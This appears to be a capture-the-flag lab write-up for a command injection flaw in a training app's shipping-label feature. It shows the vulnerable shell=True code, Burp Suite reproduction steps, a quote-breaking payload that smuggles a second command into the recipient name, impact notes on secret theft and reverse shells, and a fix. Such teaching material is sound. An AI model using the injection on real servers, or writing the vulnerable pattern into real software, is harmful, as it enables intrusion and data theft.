# Blind Command Injection — Shipping Label

## 1. Vulnerability Title

**Blind OS Command Injection via Shipping Label (CWE-78)**

## 2. Description

ScalerKart's shipping label generation feature executes a shell command with unsanitized user input via `subprocess.run(shell=True)`. The `recipient_name` parameter is interpolated directly into a shell command using single-quote wrapping, which an attacker can break out of to inject arbitrary system commands.

The vulnerability exists in `queue_label()`:

```python
result = subprocess.run(
    f"label-printer '{recipient_name}' --order {order_id}",
    shell=True,      # <-- DANGEROUS
    capture_output=True,
    text=True,
)
```

The command `label-printer 'INPUT' --order N` wraps user input in single quotes. Injecting a single quote closes the quoted string, allowing arbitrary commands after `;`, `&&`, or `|`.

## 3. Steps to Reproduce (via Burp Suite)

### Setup
Launch Burp Suite, proxy at `127.0.0.1:8080`. Login as `customer1`. Navigate to `/orders`.

### Step 1: Capture the label generation request
In the orders page, locate the "Generate Shipping Label" section. Turn on Burp **Intercept**. Type any name in "Recipient name" and click "Print". Burp captures the POST to `/orders/1/label`.

![alt](../images/cmi-burp-repeater.png)

Forward the intercepted request and check **HTTP History**. Find the POST and **Send to Repeater**.

### Step 2: Inject commands in Burp Repeater
In Repeater, modify the `recipient_name` to break out of the single-quoted shell command:

```
POST /orders/1/label HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"recipient_name": "x' && echo INJECTED && echo '"}
```

The payload `x' && echo INJECTED && echo '` breaks the shell command:
- `label-printer 'x'` → prints normally
- `&& echo INJECTED` → executes injected command
- `&& echo ''` → closes the remaining quote

![alt](../images/cmi-repeater-injected.png)

**Send** the request. Response: `{"status":"queued"}`

### Step 3: Check command output via status endpoint
In Repeater, change the request to `GET /orders/1/label/status`:

**Response**:
```json
{"log": "Label printed for x\nINJECTED\n --order 1\n"}
```

The output contains `INJECTED` — confirming the `echo` command executed on the server! The log deviates from the expected `Label printed for x' && echo INJECTED && echo ''\n`, triggering the challenge solve.

![alt](../images/cmit-status-url.png)

### Step 4: Check leaderboard
Refresh status page. Challenge marked as **Solved**.

![Leaderboard showing Command Injection Solved - screenshot to be added]

## 4. Impact

| Category | Details |
|----------|---------|
| **Remote Code Execution** | Execute any command as the app user |
| **Data Theft** | `cat /app/data/*` to steal secrets |
| **Reverse Shell** | Establish persistent access to the server |
| **Lateral Movement** | Access internal network resources |

**CVSS Vector**: AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H

| Metric | Value |
|--------|-------|
| Attack Vector | Network |
| Attack Complexity | Low |
| Privileges Required | Low |
| User Interaction | None |
| Scope | Unchanged |
| Confidentiality | High |
| Integrity | High |
| Availability | High |

**CVSS 3.1 Score: 8.8 (High)**

## 5. Remediation

```python
# SECURE: Use list args with shell=False
result = subprocess.run(
    ["label-printer", recipient_name, "--order", str(order_id)],
    shell=False,
    capture_output=True,
    text=True,
)
```

## 6. CVSS Score

**CVSS v3.1: 8.8 (HIGH)** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`
